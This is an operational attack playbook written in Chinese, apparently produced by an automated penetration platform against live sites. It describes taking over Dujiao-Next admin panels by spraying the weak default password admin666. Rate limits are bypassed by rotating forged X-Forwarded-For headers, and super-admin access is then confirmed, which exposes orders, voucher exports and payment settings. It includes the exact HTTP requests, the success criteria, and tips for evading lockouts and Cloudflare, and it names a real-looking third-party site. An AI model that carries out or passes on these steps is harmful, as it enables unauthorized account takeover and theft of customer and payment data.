# Dujiao-Next Admin 后台弱凭据 admin/admin666 直接接管

## 前置条件
- 目标可直接访问（本例经 Cloudflare 前置，不影响 JSON API）
- 后台入口：https://<admin-domain>/api/v1/admin/login（SPA title=Dujiao-Next Admin，Go+Vue3）
- 目标无 2FA（登录响应 requires_totp=false）

## 步骤 1：XFF 限流绕过 + 弱口令喷洒
登录接口按 X-Forwarded-For 限流，伪造内网 IP（172.31.x.x 轮换）可无限速喷洒。本例 39 次内命中。

```
POST /api/v1/admin/login HTTP/2
Host: admin.<domain>
Content-Type: application/json
X-Forwarded-For: 172.31.9.9

{"username":"admin","password":"admin666"}
```

判据：HTTP 200 且 body `{"status_code":0,"msg":"success","data":{"token":"eyJ...","user":{"id":1,"username":"admin"}}}`。错误口令返回非 0 status_code。

成功响应示例：
```json
{"status_code":0,"msg":"success","data":{"token":"<REDACTED>","user":{"id":1,"username":"admin"}}}
```

## 步骤 2：确认超管权限
```
GET /api/v1/admin/authz/me HTTP/2
Host: admin.<domain>
Authorization: Bearer <token>
```

判据：`{"status_code":0,"data":{"admin_id":1,"is_super":true,...}}` —— is_super=true 即全量 /api/v1/admin/* 数据面可访问（订单列表、兑换凭证导出 CSV、支付配置等）。

## Token 特征
JWT（HS256），payload {"admin_id":1,"username":"admin","typ":"access"}，有效期 24h。

## 失败常见原因
- 伪造 XFF 不生效：该站可能不信任该头，观察是否仍返回 429/锁定（对照 ky.bzjka.top 那套 Dujiao-Next 第 5 次失败即 900s 锁定——先小流量试 4 次再换 XFF）
- 登录响应含 requires_totp=true → 有 2FA，此路不通
- 用户名非 admin：先看前端 /assets/*.js 里的默认账号或错误回显枚举
- Cloudflare 拦截：换 UA / 降低频率

## 来源
task#15 finding#588，2026-11-13 平台执行机 curl + python spray.py，证据落盘 /opt/artex/data/tasks/15/i14033/